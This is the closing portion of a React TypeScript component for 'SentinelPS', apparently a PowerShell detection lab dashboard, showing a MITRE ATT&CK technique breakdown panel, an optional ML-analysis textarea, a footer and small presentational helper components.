            <section className="panel"><PanelHeader eyebrow="MITRE ATT&CK / OBSERVED" title="Technique breakdown" meta="FROM LIVE EVENTS" /><div className="panel-body bars">
              {eventBreakdown.techniques.length > 0 ? eventBreakdown.techniques.map((item) => <div className="bar-item" key={item.mitre}><div><strong>{item.mitre}</strong><span>{item.count} events</span></div><div className="bar-track"><i style={{ width: `${Math.round(item.count / eventBreakdown.total * 100)}%` }} /></div><small>Observed in received Windows telemetry</small></div>) : <div className="empty-state">No MITRE-mapped live events yet. Technique counts will appear when matching endpoint events arrive.</div>}
            </div></section>
            <section className="panel"><PanelHeader eyebrow="ML BASELINE" title="Optional model inference" meta="SYNTHETIC DATASET" /><div className="panel-body ml-baseline">
              <label>PowerShell text for ML analysis<textarea rows={3} value={mlCommand} onChange={(event) => setMlCommand(event.target.value)} /></label>
              <button className="secondary-btn" onClick={runMlAnalysis} disabled={mlBusy}>{mlBusy ? 'Analyzing…' : 'Run ML baseline'}</button>
              <p>{mlStatus}</p>
              <div className="disclaimer"><span>ⓘ</span><p>Live analytics above are calculated from API events. ML inference remains an optional synthetic-data baseline, not production-validated.</p></div>
            </div></section>
          </div>
        )}
        <footer className="footer"><span>SentinelPS <b>·</b> PowerShell Detection Lab</span><span>{apiConnected ? "LIVE TELEMETRY VIEW" : "AWAITING LIVE API"} <i /> NO AUTOMATED RESPONSE ACTIONS</span></footer>
        </main>
      </div>
    </div>
  )
}

function Metric({ label, value, icon, tone, detail }: { label: string; value: string; icon: string; tone: string; detail: string }) {
  return <div className="metric-card"><div className="metric-top"><span>{label}</span><span className={`metric-icon ${tone}`}>{icon}</span></div><div className="metric-value">{value}</div><div className="metric-detail"><i className={tone} />{detail}</div></div>
}
function PanelHeader({ eyebrow, title, meta }: { eyebrow: string; title: string; meta: string }) {
  return <div className="panel-header"><div><span className="panel-eyebrow">{eyebrow}</span><h2>{title}</h2></div><span className="panel-meta">{meta}</span></div>
}
function Detail({ label, value, mono = false }: { label: string; value: string; mono?: boolean }) {
  return <div className="detail-row"><span>{label}</span><strong className={mono ? 'mono' : ''}>{value}</strong></div>
}
function Stage({ number, icon, title, description, tags }: { number: string; icon: string; title: string; description: string; tags: string[] }) {
  return <article className="stage-card"><div className="stage-top"><span className="stage-icon">{icon}</span><span className="stage-number">STAGE {number}</span></div><h3>{title}</h3><p>{description}</p><div className="stage-tags">{tags.map((tag) => <span key={tag}>{tag}</span>)}</div></article>
}
export default App
